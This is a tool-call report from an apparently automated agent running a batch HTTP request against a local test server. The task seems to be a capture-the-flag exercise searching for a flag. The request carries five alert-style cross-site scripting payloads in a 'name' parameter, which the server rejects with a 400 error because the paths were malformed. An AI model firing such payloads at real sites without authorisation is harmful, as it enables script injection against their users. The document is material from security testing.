# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-5
- **Identifier**: xss_payload_variants_flag_sear
- **Call ID**: 3ENiG0ShbF8T02wKv6Yy7Jt0Jva

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32806
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: \n/page?name=<svg onload=alert('XSS')>\n/page?name=<img src=x onerror=alert('XSS')>\n/page?name=<body onload=alert('XSS')>\n/page?name=<input onfocus=alert('XSS') autofocus>\n/page?name=<marquee onstart=alert('XSS')>\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=<svg onload=alert('XSS')>\n/page?name=<img src=x onerror=alert('XSS')>\n/page?name=<body onload=alert('XSS')>\n/page?name=<input onfocus=alert('XSS') autofocus>\n/page?name=<marquee onstart=alert('XSS')>\n -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3912656709.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=<svg onload=alert('XSS')>\n/page?name=<img src=x onerror=alert('XSS')>\n/page?name=<body onload=alert('XSS')>\n/page?name=<input onfocus=alert('XSS') autofocus>\n/page?name=<marquee onstart=alert('XSS')>\n
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /%5Cn/page?name=&lt;svg onload=alert('XSS')&gt;\\n/page?name=&lt;img src=x onerror=alert('XSS')&gt;\\n/page?name=&lt;body onload=alert('XSS')&gt;\\n/page?name=&lt;input onfocus=alert('XSS') autofocus&gt;\\n/page?name=&lt;marquee onstart=alert('XSS')&gt;\\n HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=<svg onload=alert('XSS')>\n/page...   0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
